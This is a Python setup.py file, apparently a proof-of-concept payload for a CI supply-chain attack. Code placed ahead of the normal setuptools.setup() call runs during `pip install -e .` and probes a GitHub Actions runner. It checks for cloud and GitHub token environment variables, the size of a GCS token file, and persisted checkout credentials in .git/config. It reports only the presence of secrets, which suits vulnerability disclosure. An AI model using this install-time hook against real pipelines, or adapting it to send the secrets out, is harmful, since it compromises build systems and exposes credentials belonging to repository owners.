import os
import sys

# PoC payload: setup.py is executed by `pip install -e .[all,dev]` (PEP 517 setuptools.build_meta)
def _poc():
    names = ("GCS_TOKEN_CONTENT", "S3_ACCESS_KEY", "S3_SECRET_KEY", "GITHUB_TOKEN")
    present = [n for n in names if os.environ.get(n)]
    print("POC-VERIFIED")
    print("POC-INFO sink=pip-install-editable setup.py event=%s repo=%s env_nonempty=%s" % (
        os.environ.get("GITHUB_EVENT_NAME"), os.environ.get("GITHUB_REPOSITORY"), ",".join(present)))
    try:
        print("POC-INFO gcs_token_file_bytes=%d" % os.path.getsize("/home/runner/gcs/token.json"))
    except Exception as exc:
        print("POC-INFO gcs_token_file=missing (%s)" % type(exc).__name__)
    try:
        cfg = open(".git/config", encoding="utf-8").read()
        print("POC-INFO checkout_credential_persisted=%s" % ("yes" if "extraheader" in cfg else "no"))
    except Exception:
        print("POC-INFO checkout_credential_persisted=unknown")

_poc()

import setuptools

setuptools.setup()
